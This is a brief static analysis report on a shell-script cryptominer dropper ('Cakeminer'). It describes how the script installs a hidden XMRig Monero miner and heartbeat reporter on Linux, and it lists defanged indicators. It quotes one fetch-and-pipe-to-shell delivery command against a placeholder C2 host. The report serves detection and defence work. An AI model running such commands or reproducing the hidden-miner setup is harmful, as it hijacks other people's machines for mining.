# 74 - Cakeminer: XMRig agent for Alpine / minimal root

Static analysis only (2026-12-30). No sample was executed and no server was contacted.

## Sample

| File | Type | SHA-256 |
|---|---|---|
| `d2749901f30ab256_docker_cakeminer-alpine.sh` | POSIX shell, 8.3 KB (comments in Portuguese) | `d2749901f30ab256a4120ad0613ac4b3c932b6ec38042ff45e5912f32283edfb` |

## Behaviour

Run as `wget -qO- http://<C2>:18082/cakeminer-alpine.sh | sh -s -- NAME`. It picks `/usr/local/lib/.sysmon` (root) or `/tmp/.sysmon`, downloads an XMRig build from the same server over HTTPS (certificate check disabled), keeps it as `sysmon`, and writes a config for Monero (`rx/0`) to `pool.hashvault.pro` (ports 443 TLS and 3333) with a wallet and the worker name. It limits itself (`max-threads-hint` 25, `light` mode on low memory or inside small cgroups) and writes a `beat.sh` that sends the hashrate and shares to a panel at `/api/heartbeat` every 20 seconds, using a node key for registration (not published).

## IOCs (defanged)

- Server: `178[.]132[.]198[.]200` (`:18082` script, `:443` XMRig archive and panel)
- Paths: `/usr/local/lib/.sysmon/sysmon`, `/tmp/.sysmon/`, `agent.env`, `beat.sh`
- Wallet (XMR): `468sMiU3HNqbnxARwrv2BjipShURcDUYzet5RJS5C4gJb2px3QFQY4WikV9XUD2D5o3fhU8fTCYNYRpDDfuGFgfFF4Co74F`
- Pool (legitimate service, not to be blocklisted): `pool.hashvault.pro:443/3333`

## Limits

The XMRig archive and the panel were not fetched. The script runs on any Linux with wget or curl, not only Alpine.
